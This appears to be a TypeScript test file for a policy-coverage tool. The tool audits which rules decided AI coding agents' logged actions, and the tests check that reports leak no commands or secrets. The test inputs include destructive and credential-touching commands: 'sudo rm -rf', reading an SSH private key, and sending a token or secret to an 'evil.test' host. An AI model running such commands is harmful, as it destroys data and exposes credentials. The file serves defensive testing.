import { mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { coverageCommand } from '../src/commands/coverage.js';
import { coverageOf } from '../src/coverage/index.js';
import { projectFolder, type SeenAction } from '../src/learn/logs.js';
import { cleanup, policyFrom, tempDir } from './helpers.js';

const now = new Date().toISOString();

const POLICY = `---
policy: p
default:
  effect: auto_approve
---

## Rules

\`\`\`rules
- id: no-force-push-main
  match:
    action: code.branch.push
    when: "args.force && args.branch == 'main'"
  effect: deny
- id: no-sudo
  match:
    action: shell.command.run
    when: "args.command.startsWith('sudo')"
  effect: deny
- id: no-refunds
  match:
    action: payment.refund
  effect: deny
- id: tests-are-fine
  match:
    action: shell.command.run
    when: "args.command == 'npm test'"
  effect: auto_approve
\`\`\`
`;

const seen = (action: string, args: Record<string, unknown>, agent: SeenAction['agent'] = 'claude-code'): SeenAction => ({ agent, session: 's', call: 1, action, args, outcome: 'ran' });

describe('coverage: what decided each action (wp-201 21.8, 21.9)', () => {
  const policy = policyFrom({ 'POLICY.md': POLICY });

  it('counts an action held by an enforced rule, an allow rule, an advice-only rule and the default', () => {
    const [c] = coverageOf(policy, [
      seen('shell.command.run', { command: 'sudo rm x' }),
      seen('code.branch.push', { force: true, branch: 'main' }),
      seen('shell.command.run', { command: 'npm test' }),
      seen('payment.refund', { amount: 5 }),
      seen('shell.command.run', { command: 'ls' }),
      seen('file.write', { path: 'a.txt' }),
    ])!;
    expect(c.tool).toBe('claude-code');
    expect(c.actions).toBe(6);
    expect(c.held).toBe(2);
    expect(c.allowed).toBe(1);
    expect(c.adviceOnly).toBe(1);
    expect(c.byDefault).toBe(2);
    expect(c.noRule).toBe(0);
    expect(c.adviceBuckets).toEqual([{ key: 'payment.refund', count: 1, rule: 'no-refunds' }]);
  });

  it('names a shell command by its program and subcommand and a file action by its key alone', () => {
    const [c] = coverageOf(policy, [
      seen('shell.command.run', { command: 'git status' }),
      seen('shell.command.run', { command: 'git status --short' }),
      seen('shell.command.run', { command: 'ls' }),
      seen('file.write', { path: 'secrets/prod.key' }),
      seen('file.write', { path: 'docs/a.md' }),
    ])!;
    expect(c.defaultBuckets).toEqual([
      { key: 'file.write', count: 2 },
      { key: 'shell.command.run (git status)', count: 2 },
      { key: 'shell.command.run (ls)', count: 1 },
    ]);
  });

  it('holds no command text, path, URL or secret in what it reports', () => {
    const cs = coverageOf(policy, [
      seen('shell.command.run', { command: 'curl -H "Authorization: Bearer sk_live_abcdefghijklmnop1234" https://x.test/a?token=zzz' }),
      seen('shell.command.run', { command: 'FOO=hunter2hunter2 ./deploy.sh --key abc123' }),
      seen('file.read', { path: '/home/me/.ssh/id_ed25519' }),
      seen('web.fetch', { url: 'https://evil.test/?q=secretvalue', host: 'evil.test' }),
    ]);
    const json = JSON.stringify(cs);
    for (const leak of ['sk_live', 'Bearer', 'zzz', 'hunter2', 'abc123', '.ssh', 'id_ed25519', 'secretvalue', 'evil.test', 'deploy.sh']) expect(json).not.toContain(leak);
  });

  it('keeps each tool apart', () => {
    const cs = coverageOf(policy, [seen('shell.command.run', { command: 'ls' }, 'claude-code'), seen('shell.command.run', { command: 'ls' }, 'codex'), seen('shell.command.run', { command: 'ls' }, 'codex')]);
    expect(cs.map((c) => [c.tool, c.actions])).toEqual([['claude-code', 1], ['codex', 2]]);
  });

  it('counts a call no rule and no default decides as decided by no rule', () => {
    const none = policyFrom({ 'POLICY.md': POLICY.replace('default:\n  effect: auto_approve\n', '') });
    const [c] = coverageOf(none, [seen('web.fetch', { url: 'https://a.test', host: 'a.test' })])!;
    expect(c.noRule).toBe(1);
    expect(c.noRuleBuckets).toEqual([{ key: 'web.fetch', count: 1 }]);
  });
});

describe('policyascode coverage on session logs (wp-201 21.8, 21.9)', () => {
  function machine(commands: string[]): { root: string; home: string } {
    const root = tempDir();
    const home = tempDir();
    mkdirSync(join(root, '.git'));
    writeFileSync(join(root, '.git', 'HEAD'), 'ref: refs/heads/main\n');
    writeFileSync(join(root, 'POLICY.md'), POLICY);
    const dir = join(home, '.claude', 'projects', projectFolder(root));
    mkdirSync(dir, { recursive: true });
    const lines: string[] = [];
    commands.forEach((command, i) => {
      const id = `toolu_${i}`;
      lines.push(JSON.stringify({ type: 'assistant', cwd: root, sessionId: 'sess-1', timestamp: now, message: { role: 'assistant', content: [{ type: 'tool_use', id, name: 'Bash', input: { command } }] } }));
      lines.push(JSON.stringify({ type: 'user', cwd: root, sessionId: 'sess-1', timestamp: now, message: { role: 'user', content: [{ type: 'tool_result', tool_use_id: id, content: 'ok' }] }, permissionDecision: { decision: 'accept', source: 'config', reasonType: 'mode' } }));
    });
    writeFileSync(join(dir, 'sess-1.jsonl'), lines.join('\n') + '\n');
    return { root, home };
  }

  const run = async (m: { root: string; home: string }, extra: { json?: boolean; days?: number } = {}) => {
    const out: string[] = [];
    const err: string[] = [];
    const code = await coverageCommand({ cwd: m.root, home: m.home, io: { out: (s: string) => out.push(s), err: (s: string) => err.push(s) }, ...extra });
    return { code, out: out.join('\n'), err: err.join('\n') };
  };

  it('prints a table and the commands no rule decided, with no command text', async () => {
    const m = machine(['npm test', 'sudo rm -rf /tmp/x', 'git status', 'git status', 'mysql -p hunter2hunter2 prod']);
    try {
      const r = await run(m);
      expect(r.code).toBe(0);
      expect(r.out).toContain('claude-code: ');
      expect(r.out).toMatch(/decided by a rule the tool enforces \(deny or ask\)\s+\d+/);
      expect(r.out).toContain('shell.command.run (git status)');
      expect(r.out).toContain('Nothing is sent');
      expect(r.out).not.toContain('hunter2');
      expect(r.out).not.toContain('rm -rf');
      expect(r.out).not.toContain('/tmp/x');
    } finally {
      cleanup(m.root);
      cleanup(m.home);
    }
  });

  it('prints JSON with --json, and the JSON holds no command text either', async () => {
    const m = machine(['npm test', 'git status --short', 'mysql -p hunter2hunter2 prod']);
    try {
      const r = await run(m, { json: true });
      const data = JSON.parse(r.out) as { tools: Array<{ tool: string; byDefault: number }>; calls: number };
      expect(data.tools[0]!.tool).toBe('claude-code');
      expect(data.calls).toBe(3);
      expect(r.out).not.toContain('hunter2');
      expect(r.out).not.toContain('--short');
    } finally {
      cleanup(m.root);
      cleanup(m.home);
    }
  });

  it('says it found none when there are no sessions, and rejects a bad --days', async () => {
    const m = machine([]);
    try {
      expect((await run(m)).out).toContain('found none');
      const bad = await run(m, { days: 0 });
      expect(bad.code).toBe(1);
      expect(bad.err).toContain('--days must be a number above 0');
    } finally {
      cleanup(m.root);
      cleanup(m.home);
    }
  });
});
